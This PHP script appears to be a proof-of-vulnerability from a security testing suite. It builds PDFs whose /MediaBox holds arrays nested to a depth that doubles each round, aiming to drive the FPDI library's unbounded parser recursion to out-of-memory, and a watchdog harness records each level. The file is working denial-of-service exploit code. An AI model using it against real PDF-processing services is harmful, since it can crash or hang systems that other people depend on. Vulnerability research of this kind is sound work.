<?php
declare(strict_types=1);
/* PoV: fpdi / nested_array — n-deep nested array as /MediaBox -> readValue/PdfArray::parse recursion, no depth counter
 * Amplifier: n-deep nested array as /MediaBox -> readValue/PdfArray::parse recursion, no depth counter
 * Expected terminal signal: out-of-memory.
 *   composer install && php instances/01-nested-array/pov/main.php
 */
require __DIR__ . '/../../../vendor/autoload.php';

function generate(int $n): string {
    $build_pdf = function (string $box): string {
    $objs = [
        1 => '<< /Type /Catalog /Pages 2 0 R >>',
        2 => '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
        3 => "<< /Type /Page /Parent 2 0 R /MediaBox $box >>",
    ];

    $body = "%PDF-1.5\n";
    $offsets = [];
    foreach ($objs as $num => $dict) {
        $offsets[$num] = strlen($body);
        $body .= "$num 0 obj\n$dict\nendobj\n";
    }

    $xrefOffset = strlen($body);
    $xref = "xref\n0 4\r\n" . sprintf("%010d %05d f\r\n", 0, 65535);
    for ($i = 1; $i <= 3; $i++) {
        $xref .= sprintf("%010d %05d n\r\n", $offsets[$i], 0);
    }
    $trailer = "trailer\n<< /Size 4 /Root 1 0 R >>\n";

    return $body . $xref . $trailer . "startxref\n$xrefOffset\n%%EOF\n";
};
return $build_pdf(str_repeat('[', $n) . '0 0 1 1' . str_repeat(']', $n));
}

function consume(string $data): void {
    $parser = new \setasign\Fpdi\PdfParser\PdfParser(\setasign\Fpdi\PdfParser\StreamReader::createByString($data));
$reader = new \setasign\Fpdi\PdfReader\PdfReader($parser);
$reader->getPage(1);
}

/* --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) --- */
function pov_bounded(\Throwable $e): string {
    $lines = explode("\n", $e->getMessage() . "\n" . $e->getTraceAsString());
    if (count($lines) > 40) { $lines = array_slice($lines, 0, 40); }
    return implode("\n", $lines);
}
function pov_escalate(callable $generate, callable $consume): void {
    // 60s watchdog via pcntl if available; a hard fatal (OOM / stack) aborts uncaught.
    if (function_exists('pcntl_async_signals') && function_exists('pcntl_alarm')) {
        pcntl_async_signals(true);
        pcntl_signal(SIGALRM, function () {
            echo "timeout reached\n";
            flush();
            exit(3);
        });
        pcntl_alarm(60);
    }
    $level = 1;
    while (true) {
        echo "input at level {$level} started\n"; flush();
        $t0 = hrtime(true);
        $data = $generate($level);
        $genUs = intdiv(hrtime(true) - $t0, 1000);
        $t1 = hrtime(true);
        try {
            $consume($data);
            $loadUs = intdiv(hrtime(true) - $t1, 1000);
            $bytes = strlen($data);
            echo "input at level {$level} is {$bytes} bytes, generated in {$genUs}ms and consumed in {$loadUs}ms\n";
        } catch (\Throwable $e) {
            // benign per-level domain error (a guard): report and continue
            echo "--- other exception stacktrace started here --- \n";
            echo "at input level {$level} (consumption)\n";
            echo pov_bounded($e) . "\n";
            echo "--- other exception stacktrace ends here --- \n";
        }
        flush();
        $level *= 2;
    }
}

pov_escalate('generate', 'consume');
